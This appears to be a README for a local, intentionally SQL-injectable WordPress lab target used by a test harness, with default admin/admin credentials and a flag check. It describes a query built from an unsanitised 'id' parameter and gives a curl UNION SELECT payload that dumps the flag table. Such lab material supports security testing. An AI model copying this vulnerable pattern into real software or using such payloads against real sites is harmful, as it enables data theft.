# wordpress-sqli

Self-contained WordPress target: WordPress 7.2, MariaDB 10.11, PHP's built-in
HTTP server and an intentionally SQL-injectable mu-plugin. It is built from the
locally cached `docker.io/library/debian:bookworm-slim` base image.

## Target

```text
http://127.0.0.1:18081/
```

Admin credentials:

```text
admin / admin
```

## SQL injection

The mu-plugin exposes an unauthenticated endpoint and concatenates the `id`
parameter directly into a `$wpdb` query:

```text
/?exocomp_sqli=1&id=1
```

Example payload that dumps the demo flag:

```bash
curl -s 'http://127.0.0.1:18081/' \
  --get \
  --data-urlencode 'exocomp_sqli=1' \
  --data-urlencode 'id=0 UNION SELECT 1,flag,3 FROM wp_demo_flags'
```

The flag also exists at `/tmp/flag.txt` for consistency, but the SQL injection
check uses the `wp_demo_flags` table.

## Runtime layout

- MariaDB is initialised inside the container and listens on
  `127.0.0.1:3306` only.
- WordPress is installed non-interactively with WP-CLI on first start.
- PHP serves the site on `0.0.0.0:8080`.
- The harness publishes the site on `127.0.0.1:18081`.

## Checks

```bash
./build/harness check wordpress-sqli
```

Runs the UNION-based SQL injection probe and verifies the flag is returned.
